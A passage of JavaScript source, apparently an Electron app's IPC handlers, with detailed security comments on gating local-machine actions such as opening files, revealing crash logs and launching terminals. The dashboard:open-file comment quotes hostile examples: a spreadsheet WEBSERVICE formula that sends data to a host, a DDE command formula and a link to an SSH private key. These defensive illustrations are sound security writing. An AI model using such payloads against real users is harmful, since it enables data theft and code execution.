    // this call's own probe has by then proven a foreign holder, and
    // `settleProbeOutcome("refused")` drops the positive outright, so
    // `positiveIsPaintable` is false for the next `items` call.
    ipcMain.handle("app-menu:execute", async (event, id, index) => {
      try {
        // Captured BEFORE the await, because the await is precisely what makes
        // this necessary. The custom click handlers in window-lifecycle.js
        // (`reload`, `forceReload`, `toggleDevTools` and `zoomMenuItem`'s three
        // actions) take no arguments and each resolve
        // `focusedDashboardWebContents()` THEMSELVES at dispatch time, so a
        // focus change while the ownership probe runs sends the action to
        // whichever window is focused when it settles — a Reload throws away
        // the unsaved state of a window the user never clicked in. As a
        // synchronous `ipcMain.on` there was no window in which focus could
        // move, which is why `executeMenu` still asserts the premise that no
        // longer holds. Refusing is the whole remedy: the renderer refetches on
        // a `false`, so the click is declined and re-painted rather than
        // misdirected. GPT 6.1 lane finding F1 on 934946a45a.
        const focusedWindowAtRequestTime = windows.focusedDashboardWindow();
        // The window alone is not the dispatch target: the click handlers resolve
        // the focused WebContents, and a modal inside the same window (the
        // connection dialog) moves that without changing the window.
        const focusedContentsAtRequestTime = windows.focusedDashboardWebContents();
        const senderIsLocal = await resolveSenderIsLocal(event, "app-menu:execute");
        if (
          windows.focusedDashboardWindow() !== focusedWindowAtRequestTime
          || windows.focusedDashboardWebContents() !== focusedContentsAtRequestTime
        ) {
          // Through the per-sender budget, like every other refusal: a remote
          // page can queue un-awaited invokes behind one probe, and a single
          // focus switch would otherwise write one synchronous line per call.
          // `id` and `index` come from the renderer, so the line carries a
          // bounded rendering of them. GPT 6.1 lane finding on 8d4ba61bf6.
          logGateRejection(
            event.sender,
            `app-menu:execute refused ${boundedMenuArg(id)}[${boundedMenuArg(index)}]: focus moved while the `
            + "ownership probe ran, so the dispatch target is no longer the requester",
          );
          return false;
        }
        // Strict `=== true` on the way OUT for the same reason the gate is
        // strict on the way in: anything else — a caller composed against an
        // older façade that returns nothing, a truthy proxy — must read as
        // "did not dispatch" so the renderer refetches rather than trusting a
        // click that may never have fired.
        return windows.menu.execute(event.sender, id, index, senderIsLocal) === true;
      } catch (err) {
        // resolveSenderIsLocal never rejects, and windows.menu.execute
        // ordinarily catches its own click errors — but an escaping error
        // here would surface in the renderer as a thrown `invoke` rather
        // than an answer (and as a bare `.on` listener, which this channel
        // used to be, an unhandled rejection was process-fatal — Spock
        // ERR-01). Log and answer fail-closed: "could not dispatch" is
        // exactly what the refetch is the right response to.
        // Through the per-sender budget: a page can queue many invokes behind
        // one probe, and an error each of them hits would otherwise write one
        // synchronous line per call.
        logGateRejection(
          event.sender,
          `app-menu:execute dispatch failed: ${(err && err.stack) || err}`,
        );
        return false;
      }
    });
    // dev-mode-changed flips the visibility of the DevTools menu item. Only a
    // local sender may change it — otherwise a remote gateway could HIDE the
    // local user's DevTools row (clicking it is separately blocked by
    // LOCAL_ONLY_ITEM_IDS, but leaving the visibility un-gated hands a remote a
    // UI knob on the local user's window). The direction is hide rather than
    // show because the row is built visible; see the paragraph below.
    //
    // Visibility reads gate 3 STRICTLY — through the same `resolveSenderIsLocal`
    // every other gated channel uses — so an inconclusive probe refuses here as
    // it does everywhere else. A probe OUTCOME must never be read as permission:
    // the `senderProbeInconclusive` mark is keyed to a WebContents and not to the
    // document that minted it, so any reader treating that mark as a pass hands
    // one document the verdict of the one before it. The mark's only other
    // reader, `positiveIsPaintable`, uses it to WITHHOLD paint — which is why it
    // is sound there and would not be sound here.
    //
    // What refusing actually costs, stated against the menu model rather than
    // assumed: `app-menu.js` builds `devtools-toggle` with `visible: true`, so
    // the row is already offered before this channel is ever called. A refusal
    // leaves it at that built value — it does not hide it. The dashboard's only
    // caller sends `true` (`showNativeDevTools`), once on mount, so on a shell
    // of this vintage a refused call is a no-op.
    //
    // The capability the strict read protects is therefore the REVERSE of what
    // it looks like: the channel also accepts `false`, and a remote document
    // allowed through could HIDE the local user's DevTools row. That is what
    // gating buys, and it is why an inconclusive probe must not pass — a probe
    // outcome is not permission.
    //
    // The residual cost falls on a shell OLD enough to build the row hidden and
    // reveal it only on this call. There, one inconclusive probe at mount leaves
    // it hidden for the session, because the renderer's sync has empty deps and
    // never retries, and there is no grace window here the way there is on the
    // paint path. That state is permanent, not merely transient, wherever the
    // owner probe cannot run at all — `lsofListenPids` rejects on ENOENT/EACCES,
    // so a POSIX host with no `lsof` classifies every probe `unknown`. Windows
    // reaches it through a netstat or PowerShell failure, usually transiently.
    ipcMain.on("dev-mode-changed", (event, enabled) => {
      (async () => {
        if ((await resolveSenderIsLocal(event, "dev-mode-changed")) === true) {
          windows.menu.setDevMode(enabled);
        }
      })().catch((err) => {
        log(`dev-mode-changed dispatch failed: ${(err && err.stack) || err}`);
      });
    });

    // The export path announces each download it is about to start ("expect one
    // download named <name>") so the will-download handler auto-saves ONLY
    // downloads the app explicitly asked for. The expectation is keyed by the
    // ANNOUNCING FRAME's own origin (event.sender), not a renderer-supplied
    // value, so one origin cannot pre-authorise another's download; the leaf
    // name is sanitised with the same safeFilename the handler uses so both
    // sides key on the same value.
    if (downloadExpectations && typeof downloadExpectations.register === "function") {
      ipcMain.on("download:expect", (event, filename) => {
        let origin = "";
        try {
          origin = new URL(event.sender.getURL()).origin;
        } catch {
          origin = "";
        }
        downloadExpectations.register({ origin, filename: safeFilename(filename) });
      });
    }

    // The shortcuts UI reports what is ACTUALLY bound beside what was asked
    // for. Registration may have fallen back to the default or degraded to no
    // shortcut at all.
    const globalHotkeyInfo = () => ({
      accelerator: currentGlobalHotkey(),
      requested: requestedGlobalHotkey(),
      default: DEFAULT_GLOBAL_HOTKEY,
    });
    ipcMain.handle("global-hotkey:get", globalHotkeyInfo);

    // The Settings recorder stores a summon shortcut ("" turns it off) and binds
    // it at once. It is grabbed from every program on THIS machine, so only the
    // local dashboard may set it, and only a chord the recorder can produce
    // (parseRecordedHotkey): never a bare key. Requests run one at a time in
    // arrival order, gate probe included, so a Clear is never overtaken by the
    // recording sent before it. Resolves like `global-hotkey:get`, after the bind.
    let hotkeySetQueue = Promise.resolve();
    ipcMain.handle("global-hotkey:set", (event, value) => {
      const result = hotkeySetQueue.then(async () => {
        await assertLocalDashboard(event, "global-hotkey:set");
        const accelerator = parseRecordedHotkey(value);
        if (accelerator === null) {
          throw new Error("global-hotkey:set: not a shortcut the recorder can produce");
        }
        store.set("globalHotkey", accelerator);
        bindGlobalHotkey();
        return globalHotkeyInfo();
      });
      hotkeySetQueue = result.catch(() => {});
      return result;
    });

    // The theme accent and splash art are written under userData for the next
    // launch's first paint, so only the main window's dashboard reports them
    // (assertMainWindowDashboard, below; called only after registration ends).
    // A listener's throw would surface in main, so a refusal is logged and dropped.
    const fromMainWindowDashboard = (event, channel) => {
      try {
        assertMainWindowDashboard(event, channel);
        return true;
      } catch {
        return false;
      }
    };
    ipcMain.on("theme-accent-changed", (event, hex) => {
      if (fromMainWindowDashboard(event, "theme-accent-changed")) windows.chrome.setThemeAccent(hex);
    });
    ipcMain.on("theme-splash-changed", (event, image) => {
      if (!fromMainWindowDashboard(event, "theme-splash-changed")) return;
      // null (no splash) clears it; anything but { type, bytes } is dropped.
      if (image !== null && (typeof image !== "object" || !(image.bytes instanceof Uint8Array)
        || typeof image.type !== "string")) {
        return;
      }
      saveThemeSplash(app.getPath("userData"), image);
    });
    ipcMain.on("focus-mode-chrome", (event, visible) =>
      windows.chrome.focusMode(event.sender, visible));
    // Arm/disarm the off-window cursor poll that dismisses a focus-mode reveal.
    // A bare boolean: the window is the sender's, and the distance threshold is
    // the main process's, so the renderer names neither.
    ipcMain.on("focus-mode-watch-cursor", (event, watching) =>
      windows.chrome.watchFocusCursor(event.sender, watching));
    ipcMain.on("window-control", (event, action) =>
      windows.chrome.windowControl(event.sender, action, event.senderFrame));
    // The chat bubble's Copy image for an image the page cannot fetch (another
    // origin, or no async Clipboard API over plain HTTP). The renderer passes
    // CSS pixels in its own main frame; copyImageAt takes zoomed ones.
    // copyImageAt reports nothing, so success means an image reached the
    // clipboard after it was cleared. A clipboard holding formats the snapshot
    // cannot restore, such as copied files, is never cleared.
    ipcMain.handle("image:copy-at", async (event, x, y) => {
      const sender = event.sender;
      if (!sender || event.senderFrame !== sender.mainFrame) return false;
      if (!Number.isFinite(x) || !Number.isFinite(y) || x < 0 || y < 0) return false;
      const zoom = typeof sender.getZoomFactor === "function" ? sender.getZoomFactor() : 1;
      const hasRasterImage = !clipboard.readImage().isEmpty();
      const unrestorable = clipboard.availableFormats()
        .filter((f) => !isRestorableFormat(f, hasRasterImage));
      if (unrestorable.length > 0) {
        try {
          sender.copyImageAt(Math.round(x * zoom), Math.round(y * zoom));
        } catch {
          return false;
        }
        return clipboardHoldsImage(unrestorable);
      }
      const saved = snapshotClipboard();
      try {
        clipboard.clear();
        sender.copyImageAt(Math.round(x * zoom), Math.round(y * zoom));
      } catch {
        restoreClipboardIfEmpty(saved);
        return false;
      }
      if (await clipboardHoldsImage()) return true;
      restoreClipboardIfEmpty(saved);
      return false;
    });
    ipcMain.on("theme-mode-changed", (event, pref) =>
      windows.chrome.setThemeMode(pref, event.sender));
    ipcMain.on("titlebar-overlay-theme", (event, mode) =>
      windows.chrome.setTitlebarMode(mode, event.sender));

    // Electron no-ops setBadgeCount on unsupported platforms. Keep the clamp in
    // the trusted process so a malformed renderer value cannot set an absurd
    // badge on platforms which do support it.
    ipcMain.on("badge:set", (_event, count) => {
      app.setBadgeCount(clampBadgeCount(count));
    });

    // Next-launch semantics: toggling never starts or stops the running gateway.
    // Main window only: a connection window shares this preload but shows another machine.
    ipcMain.handle("local-gateway:get", async (event) => {
      assertMainWindowDashboard(event, "local-gateway:get");
      return isLocalGatewayEnabled(store);
    });
    ipcMain.handle("local-gateway:set", async (event, enabled) => {
      assertMainWindowDashboard(event, "local-gateway:set");
      return setLocalGatewayEnabled(store, enabled);
    });

    // THE local-dashboard gate. Every channel whose answer is a fact about the
    // machine in front of the user — rather than about the gateway a window
    // happens to be talking to — takes all three of these, because a connection
    // window pointed at a REMOTE gateway shares this same preload.
    //
    // One function, not one copy per channel. `wsl:detect` and both
    // `crash-reports:*` channels need the identical three gates, and three
    // hand-maintained spellings of a security check are three chances for one of
    // them to be tightened while the others are not.
    //
    // All THREE gates, never two. An earlier version of this file stopped at
    // gate 2 for the crash channels, reasoning that gate 3 exists to withhold a
    // host software inventory and that this payload is only a count and a
    // timestamp. That reasoning does not survive `crash-reports:reveal`, which
    // is not a read at all: it opens a file-manager window on the machine in
    // front of the user. A manual SSH tunnel holding the primary port appears in
    // no remote-host config, so gate 2 passes for it by construction (see
    // `isGatewayLocalForWindow`, which can only consult configured hosts) — and
    // a remote renderer would then be able to pop a local Finder/Explorer
    // window and learn whether this machine has been crashing. Gate 3 is the
    // only one that positively identifies the listener.
    //
    // Every rejection is LOGGED, not silent. The UI renders a sender rejection
    // and a genuinely empty answer ("no crashes", "no WSL install") the same
    // way, so diagnostics are the only place those two causes can be told apart.
    //
    // Most callers throw the rejection through to the renderer as a hard
    // refusal. `app-menu:execute` is the exception (see its handler above): it
    // catches the throw, treats the outcome as a boolean, and uses it as a
    // PER-ACTION gate inside `executeMenuItem`. Both callers use the same
    // three gates — the difference is only what happens on rejection.
    //
    // (assertLocalDashboard is defined at createIpcRegistrar scope, above.)

    // Crash artifacts left by a previous run, so the dashboard can say "this
    // happened" instead of leaving the user to discover it themselves.

    ipcMain.handle("crash-reports:get", async (event) => {
      await assertLocalDashboard(event, "crash-reports:get");
      // Absent injection means the shell was assembled without a collector —
      // report "nothing to see" rather than failing the renderer's first call.
      return crashNoticeSummary(
        typeof crashScan === "function" ? crashScan() : null,
        typeof nativeLoggingStatus === "function" ? nativeLoggingStatus() : null,
      );
    });

    // Reveal, never read. The renderer names no path and receives no path: this
    // resolves the log location in the trusted process from the scan it already
    // performed, so the channel cannot be turned into "open an arbitrary file
    // for me". Reveals the FILE (selected in its folder) rather than opening
    // it, because the useful gesture is "hand this directory over" — the log
    // sits beside chromium.log and the retained previous generation.
    ipcMain.handle("crash-reports:reveal", async (event) => {
      await assertLocalDashboard(event, "crash-reports:reveal");
      const scan = typeof crashScan === "function" ? crashScan() : null;
      if (!scan || !scan.crashLogPath) return { ok: false, error: "no crash log" };
      try {
        shell.showItemInFolder(scan.crashLogPath);
        return { ok: true };
      } catch (e) {
        log(`crash-reports:reveal failed: ${e && e.message}`);
        return { ok: false, error: String((e && e.message) || e) };
      }
    });

    // Purge the HTTP cache of ONE remote-crew pane origin. The renderer asks for
    // this when a pane's entry `<script type=module>` fires `error` (relayed as
    // `mc-embedded-boot stage=script-error`) and again on an explicit Retry:
    // a chunk 404 the gateway once served with `Cache-Control: immutable` is
    // replayed from this cache on every load, so no tunnel rebuild, re-mint or
    // gateway restart can ever get that pane past Loading -- only evicting the
    // entry can. Scope is the pane's ORIGIN and the `cache` data type only:
    // cookies, storage and the service worker are untouched, and the shell's
    // own origin is refused (see `purgeableOrigin`). Sender-gated like every
    // other channel that acts on this machine: the same preload serves a
    // connection window pointed at a REMOTE gateway, and only the local
    // dashboard shell -- the one that frames remote panes -- may evict a
    // loopback origin's cache; `purgeableOrigin` bounds WHICH origin, the gate
    // bounds WHO asks. After the gate, resolves to whether a purge ran and
    // never throws into the renderer: the reload that follows must go ahead
    // either way.
    ipcMain.handle("pane:clear-http-cache", async (event, origin) => {
      await assertLocalDashboard(event, "pane:clear-http-cache");
      const target = purgeableOrigin(origin, backendUrl);
      if (!target) {
        log(`${PANE_ASSETS_PREFIX} clear-http-cache refused origin=${String(origin).slice(0, 128)}`);
        return false;
      }
      const ses = event && event.sender && event.sender.session;
      if (!ses || typeof ses.clearData !== "function") {
        log(`${PANE_ASSETS_PREFIX} clear-http-cache unavailable origin=${target}`);
        return false;
      }
      try {
        await ses.clearData({ origins: [target], dataTypes: ["cache"] });
        log(`${PANE_ASSETS_PREFIX} clear-http-cache origin=${target} cleared`);
        return true;
      } catch (e) {
        log(`${PANE_ASSETS_PREFIX} clear-http-cache origin=${target} failed: ${e && e.message}`);
        return false;
      }
    });

    // What the remote Crews loaded in the asking window cost this machine, for
    // Settings -> Remote Crew. Read-only, and gated like the purge above: only
    // the local dashboard shell frames panes. `origins` are the SSH panes'
    // loopback origins as the renderer knows them; remote-crew-usage.js
    // filters them and walks the sender's own frames, so a renderer can only
    // learn about frames it already holds.
    ipcMain.handle("remote-crew:usage", async (event, origins) => {
      await assertLocalDashboard(event, "remote-crew:usage");
      const win = windows.windowForWebContents(event.sender);
      const collected = collectPaneProcesses({
        dashboard: event.sender,
        origins,
        backendUrl,
        relayPids: relayPaneProcessIds(win),
      });
      let metrics = [];
      try {
        metrics = app.getAppMetrics();
      } catch {
        metrics = [];
      }
      return summarizeUsage(collected, metrics);
    });

    // Forward the Remote Crew pane ports a window on the launch port shows.
    // In client-only mode that window's dashboard is a crew's gateway reached
    // through the app's managed forward, and each pane it frames loads a port
    // the crew's gateway opened on ITS machine, so the managed keeper must
    // carry those ports too (tunnel-keeper.js). Admitted only from a top frame
    // on the launch port's own dashboard origin, the one window the keeper's
    // forward serves; a pane, an embedded page or another port's window is
    // refused. The keeper itself answers null when this app keeps no forward
    // for the launch port, so a local gateway's dashboard asks once and loads.
    // A window's ports are released when it is destroyed.
    const paneForwardSenders = new Set();
    ipcMain.handle("remote-crew:forward-pane-ports", async (event, ports) => {
      const channel = "remote-crew:forward-pane-ports";
      const sender = event && event.sender;
      if (!sender || !event.senderFrame || event.senderFrame !== sender.mainFrame) {
        log(`${channel} rejected: sender is not a top frame`);
        throw new Error(`${channel} is restricted to the launch port's dashboard`);
      }
      let origin = "";
      try {
        origin = new URL(event.senderFrame.url).origin;
      } catch { /* an unreadable URL matches nothing */ }
      if (origin !== backendUrl) {
        log(`${channel} rejected for sender origin ${origin || "(unreadable)"}`);
        throw new Error(`${channel} is restricted to the launch port's dashboard`);
      }
      if (typeof gateway.forwardPanePorts !== "function") return null;
      const owner = sender.id;
      if (!paneForwardSenders.has(owner) && typeof sender.once === "function") {
        paneForwardSenders.add(owner);
        sender.once("destroyed", () => {
          paneForwardSenders.delete(owner);
          gateway.releasePaneForwards(owner);
        });
      }
      return gateway.forwardPanePorts(owner, ports);
    });

    // WSL2 host-runtime readout, rendered read-only by the Host runtime card.
    // Sender-restricted ON PURPOSE: the discovery result is a fact about THIS
    // machine, so only WebContents served by this shell's own local gateway may
    // enumerate it. Connection windows pointed at a remote gateway share this
    // preload and must get a rejection instead of the host's distro inventory.
    ipcMain.handle("wsl:detect", async (event) => {
      await assertLocalDashboard(event, "wsl:detect");
      return detectWsl();
    });

    // What the main window's close button does, whether the tray icon shows,
    // and whether minimizing hides the window to it. Deliberately narrower
    // than `assertLocalDashboard`, which would hide the rows from a main
    // window on a configured remote host and leave that user no way to change
    // them. The sender must be the main window's
    // top frame, still on its assigned dashboard origin. That trusts the main
    // window's dashboard, local or remote, with visible, reversible two-valued
    // preferences.
    const assertMainWindowDashboard = (event, channel) => {
      const refuse = (why) => {
        logGateRejection(event.sender, `${channel} rejected: ${why}`);
        throw new Error(`${channel} is restricted to the main window's dashboard`);
      };
      const main = windows.getMainWindow();
      if (!main || windows.windowForWebContents(event.sender) !== main) {
        refuse("sender is not the main window");
      }
      if (!event.senderFrame || event.senderFrame !== event.sender.mainFrame) {
        refuse("sender is not the top frame");
      }
      let origin = "";
      let expected = "";
      try {
        origin = new URL(event.senderFrame.url).origin;
        expected = new URL(main._mcBackendUrl).origin;
      } catch {
        // An unreadable URL matches nothing.
      }
      if (!origin || origin !== expected) {
        refuse(`sender origin ${origin || "(unreadable)"} is not the main window's dashboard`);
      }
    };
    ipcMain.handle("close-action:get", async (event) => {
      assertMainWindowDashboard(event, "close-action:get");
      return windows.closeAction.get();
    });
    ipcMain.handle("close-action:set", async (event, value) => {
      assertMainWindowDashboard(event, "close-action:set");
      return windows.closeAction.set(value);
    });
    ipcMain.handle("tray-icon:get", async (event) => {
      assertMainWindowDashboard(event, "tray-icon:get");
      return windows.trayIcon.get();
    });
    ipcMain.handle("tray-icon:set", async (event, show) => {
      assertMainWindowDashboard(event, "tray-icon:set");
      return windows.trayIcon.set(show);
    });
    ipcMain.handle("minimize-to-tray:get", async (event) => {
      assertMainWindowDashboard(event, "minimize-to-tray:get");
      return windows.minimizeToTray.get();
    });
    ipcMain.handle("minimize-to-tray:set", async (event, on) => {
      assertMainWindowDashboard(event, "minimize-to-tray:set");
      return windows.minimizeToTray.set(on);
    });

    // Open a file the chat referenced in the user's own editor, by handing its
    // path to the OS default handler on the machine in front of them.
    //
    // Sibling to `crash-reports:reveal`, and gated the same way: this is not a
    // read, it is a LAUNCH on the local machine, so it takes the full
    // three-gate local-dashboard check. A connection window pointed at a REMOTE
    // gateway shares this preload, and must never be able to open a file on the
    // host running this shell.
    //
    // Trust nothing about the path either: the chat transcript is AGENT-authored
    // (and can carry externally-influenced content), so a hostile
    // `[open](/Users/me/.ssh/id_rsa)` must not become "launch this". Hence the
    // same validation shape the `mochi-pet:open-image` handler already uses:
    //   - realpathSync BEFORE the extension test, so a `.md` symlink to a key
    //     file is judged by what it actually resolves to;
    //   - a text/document extension allowlist — a fixed set, deliberately not
    //     user-extensible (a configurable list reopens the external-scheme
    //     surface external-scheme.js documents as rejected);
    //   - a regular-file requirement;
    //   - a non-empty `openPath` return means the OS refused; surface it rather
    //     than failing silently.
    // The chip that reaches this channel is only actionable after the gateway's
    // own /api/file-read probe has already confirmed a non-sensitive regular
    // file (is_sensitive_path), so the credential-path denylist is enforced
    // upstream; the checks here are defence in depth on the launch primitive.
    ipcMain.handle("dashboard:open-file", async (event, filePath) => {
      await assertLocalDashboard(event, "dashboard:open-file");
      if (typeof filePath !== "string" || filePath === "") {
        return { ok: false, error: "no path" };
      }
      const fs = require("fs");
      const nodePath = require("path");
      const { openPathHardened } = require("./open-path");
      // ONLY extensions whose OS default handler opens the file in a
      // PLAIN-TEXT viewer/editor and CANNOT execute the file's contents. That
      // predicate -- not a hand-kept list -- is the security bar: shell.openPath
      // launches the OS default handler and the path is agent-authored, so any
      // type whose handler can run embedded content is arbitrary code execution.
      // Four families are therefore excluded, all reachable only through this
      // affordance (the built-in viewer, which renders inert, remains for them):
      //   - interpreter/shell scripts (`.js`/`.mjs`/`.cjs` -> Windows Script Host,
      //     `.py`/`.rb` -> interpreters, `.sh`/`.ps1` -> a shell);
      //   - browser ACTIVE DOCUMENTS (`.html`/`.htm`/`.svg`/`.xml`) -- the browser
      //     opens them at a `file://` origin and EXECUTES embedded JavaScript;
      //   - RICH DOCUMENTS whose default app has a content-execution surface
      //     (`.doc`/`.docx`/`.odt` -> Word/LibreOffice VBA/macros incl. AutoOpen,
      //     `.rtf` -> Word OLE, `.pdf` -> reader JavaScript). Legacy `.doc` is the
      //     clearest case (VBA/AutoOpen), but the whole family fails the predicate;
      //     and
      //   - SPREADSHEETS (`.csv`/`.tsv`/`.xls`/`.xlsx`/`.ods`). These LOOK like
      //     plain text, and that is the trap: the extension decides the app, and
      //     the default app for them is Excel / Numbers / LibreOffice Calc, which
      //     EVALUATES any cell opening with `=`, `+`, `-` or `@` as a formula. An
      //     agent-authored `=WEBSERVICE("http://host/"&A1)` exfiltrates the sheet
      //     and `=cmd|'/c ...'!A0` reaches DDE, so the bytes are executed by the
      //     handler even though nothing about the file is a program. Judge the
      //     predicate on the app that actually opens the type, not on how the
      //     bytes read to a human.
      const OPENABLE_EXTS = new Set([
        ".md", ".markdown", ".txt", ".text", ".rst", ".org", ".log",
        ".json", ".jsonc", ".json5", ".yaml", ".yml", ".toml", ".ini", ".cfg", ".conf", ".env",
        ".css", ".graphql", ".proto",
      ]);
      try {
        // realpath BEFORE the extension test: a `.md` symlink to a key file
        // must be judged by what it actually resolves to.
        const real = fs.realpathSync(filePath);
        if (!OPENABLE_EXTS.has(nodePath.extname(real).toLowerCase())) {
          return { ok: false, error: "unsupported file type" };
        }
        if (!fs.statSync(real).isFile()) {
          return { ok: false, error: "not a file" };
        }
        // Hand the launch to the hardened wrapper, not `shell.openPath`: on
        // Linux the bare `xdg-open` name resolves against the inherited PATH,
        // so an agent-writable leading entry would shadow the launcher and turn
        // an open into arbitrary code execution. `openPathHardened` narrows PATH
        // across the native launch and is a drop-in (same `Promise<string>`,
        // empty on success) -- it hardens WHICH launcher runs, while the
        // realpath/extension/isFile checks above decide WHAT it may open.
        // Non-empty return value means the OS refused to open it.
        const err = await openPathHardened(shell, real);
        if (err) {
          log(`dashboard:open-file: OS refused ${real}: ${err}`);
          return { ok: false, error: err };
        }
        return { ok: true };
      } catch (e) {
        log(`dashboard:open-file refused: ${e && e.message}`);
        return { ok: false, error: String((e && e.message) || e) };
      }
    });

    // The OS-native folder chooser behind the project picker's "Open system
    // folder picker" button. Electron's own dialog draws it from this process,
    // so it spawns nothing and needs no sandbox allowance.
    //
    // Gated like `crash-reports:reveal`: a dialog is an action on the machine in
    // front of the user, and the folder it returns is a path on THIS machine, so
    // it is only meaningful to a window whose gateway runs here. A connection
    // window pointed at a remote gateway shares this preload and is refused.
    //
    // The renderer supplies nothing. The handler reads only the event: the
    // options are fixed here, so a page cannot choose the default path, the
    // properties (files, multi-select) or the filters. The answer is the one
    // absolute folder the user chose, or null for a cancel or a malformed
    // result; a dialog that fails to open rejects, so the picker can tell the
    // user instead of reading it as a cancel. The picker validates the path
    // through the gateway's directory listing before using it. The chosen path
    // is never logged.
    ipcMain.handle("dashboard:pick-folder", async (event) => {
      await assertLocalDashboard(event, "dashboard:pick-folder");
      if (folderPickOpen) return null;
      folderPickOpen = true;
      try {
        const owner = windows.windowForWebContents(event.sender);
        const parent = owner && !(typeof owner.isDestroyed === "function" && owner.isDestroyed())
          ? owner
          : null;
        const options = { properties: ["openDirectory"] };
        let result;
        try {
          result = parent
            ? await dialog.showOpenDialog(parent, options)
            : await dialog.showOpenDialog(options);
        } catch (e) {
          log(`dashboard:pick-folder failed: ${e && e.message}`);
          throw new Error("dashboard:pick-folder could not open the folder dialog");
        }
        if (!result || result.canceled || !Array.isArray(result.filePaths)) return null;
        const picked = result.filePaths[0];
        if (typeof picked !== "string" || !require("path").isAbsolute(picked)) return null;
        return picked;
      } finally {
        folderPickOpen = false;
      }
    });

    // Whether this window may use `dashboard:pick-folder`, so the picker shows
    // the button only where it works. Runs the same gate and answers a bare
    // boolean -- the same fact a gated channel's rejection already tells -- and
    // never opens a dialog.
    ipcMain.handle("dashboard:can-pick-folder", async (event) => {
      try {
        await assertLocalDashboard(event, "dashboard:can-pick-folder");
        return true;
      } catch {
        return false;
      }
    });

    // Connect with WakaTime finishes in the system browser: its callback needs
    // the state cookie of the browser that started the sign-in. The renderer
    // passes nothing; the only URL opened is this dashboard's WakaTime panel.
    // Answers whether the OS took the hand-off.
    ipcMain.handle("wakatime:open-in-browser", async (event) => {
      await assertLocalDashboard(event, "wakatime:open-in-browser");
      try {
        await shell.openExternal(`${backendUrl}/settings/usage?view=wakatime`);
        return true;
      } catch (e) {
        log(`wakatime:open-in-browser failed: ${e && e.message}`);
        return false;
      }
    });

    // First-run setup's "connect to a crew on another machine" exit. It stops the
    // gateway this app started and reconnects the main window to a crew the
    // user names, so it is an action on the machine in front of the user and
    // takes the full three-gate check. The supervisor then decides from its own
    // state whether that window may switch: the main window only, on a gateway
    // this app spawned. The renderer supplies nothing either way.
    //
    // `can-...` answers a bare boolean so setup shows the link only where the
    // switch works, and never opens the form.
    ipcMain.handle("first-run:can-use-remote-crew", async (event) => {
      try {
        await assertLocalDashboard(event, "first-run:can-use-remote-crew");
      } catch {
        return false;
      }
      return gateway.canSwitchToRemoteCrew(windows.windowForWebContents(event.sender)) === true;
    });
    ipcMain.handle("first-run:use-remote-crew", async (event) => {
      await assertLocalDashboard(event, "first-run:use-remote-crew");
      return gateway.switchToRemoteCrew(windows.windowForWebContents(event.sender));
    });

    // Settings → About's Restart gateway. It stops and respawns the gateway this
    // app runs, so it takes the same three-gate check, and the supervisor alone
    // decides from its own state whether the sender's window may restart: the
    // main window, connected to a gateway this app spawned. `can-...` answers a
    // bare boolean so About shows the control only where the restart works.
    ipcMain.handle("gateway:can-restart", async (event) => {
      try {
        await assertLocalDashboard(event, "gateway:can-restart");
      } catch {
        return false;
      }
      return gateway.canRestartGateway(windows.windowForWebContents(event.sender)) === true;
    });
    ipcMain.handle("gateway:restart", async (event) => {
      await assertLocalDashboard(event, "gateway:restart");
      return gateway.restartGateway(windows.windowForWebContents(event.sender));
    });

    // Open the user's own terminal app in a project directory. Gated like
    // `dashboard:open-file` because it is a LAUNCH on the machine in front of
    // the user, and a connection window pointed at a remote gateway shares this
    // preload.
    //
    // `detect` lists the allowlisted apps installed here, for the Settings
    // picker; the pick itself is gateway config. `open` takes the opaque grant
    // the gateway minted after its own checks (owner, direct-local request,
    // integrated terminal enabled, an app picked) and starts nothing unless the
    // gateway redeems it. The app id and the directory come from that
    // redemption, the binary and argv from the allowlist in
    // external-terminal.js, and no OS opener is involved at any step.
    //
    // `detect` answers a refused window `{ apps: [], capable: false }` instead
    // of rejecting, as `dashboard:can-pick-folder` answers false: a desktop
    // window reaching a remote crew through an SSH tunnel is an ordinary
    // window that can never launch here, not a failed check, so the renderer
    // hides the row and the picker rather than reporting an error a Retry
    // cannot clear. The gate still runs (and logs) before any probe, so a
    // refused window learns only this one bit, and `open` keeps rejecting.
    ipcMain.handle("external-terminal:detect", async (event) => {
      try {
        await assertLocalDashboard(event, "external-terminal:detect");
      } catch {
        return { apps: [], capable: false };
      }
      // No allowlisted app for this platform (Windows): nothing to pick.
      if (!externalTerminal.platformHasTerminals()) return { apps: [], capable: false };
      return { apps: externalTerminal.detectTerminals(), capable: true };
    });
    ipcMain.handle("external-terminal:open", async (event, grant) => {
      await assertLocalDashboard(event, "external-terminal:open");
      return externalTerminal.launchFromGrant(grant, {
        backendUrl,
        getSecret: () => readInternalSecret(backendUrl),
        fetchFn,
        log,
      });
    });

    // Open a remote Crew reached through the Kiro relay, in its own window
    // (relay-crew-open.js). The renderer sends only the endpoint ID; main asks
    // this shell's own gateway for the access token with the local secret, so
    // neither the token nor the Crew URL crosses the bridge. Gated like
    // `external-terminal:open`, because a connection window pointed at a
    // remote gateway shares this preload. Never rejects: the dashboard gets
    // `{ ok }` or `{ ok: false, error }`.
    ipcMain.handle("relay-crew:open", async (event, endpointId) => {
      if (!isEndpointId(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      try {
        await assertLocalDashboard(event, "relay-crew:open");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      return relayCrewOpener().open(endpointId);
    });

    // Close every relay Crew window now: the dashboard calls this once its own
    // Sign out or Switch account has landed. Takes nothing from the renderer and
    // can only close. Gated like `relay-crew:open`. Reads the opener without
    // building it, so a shell that never opened a relay Crew does nothing.
    ipcMain.handle("relay-crew:close-all", async (event) => {
      try {
        await assertLocalDashboard(event, "relay-crew:close-all");
      } catch {
        return;
      }
      if (relayOpener) relayOpener.closeAll("SIGNED_OUT");
    });

    // A relay Crew as a pane in the main window, below the dashboard's own top
    // bar, instead of in a window of its own. Nothing in the dashboard calls
    // these yet. The renderer sends the endpoint ID and the pane's rect in CSS
    // px with its own viewport size (as `browser:set-bounds` does); main picks
    // the window and the dashboard view itself. The pane's page gets no preload,
    // so it can send none of these. Never rejects.
    const paneRect = (parent, rect, viewport) => {
      const content = parent.getContentBounds();
      return normalizeBounds(scaleRect(rect, deriveScale(viewport, content)), content);
    };
    // Another local dashboard window's open goes to the main window's
    // dashboard while it listens (relay-crew-handoff.js).
    const relayHandoff = createRelayCrewHandoff({ showMainWindow: (o) => windows.showMainWindow(o) });
    ipcMain.handle("relay-crew:open-requests", async (event, on, seq) => {
      try {
        await assertLocalDashboard(event, "relay-crew:open-requests");
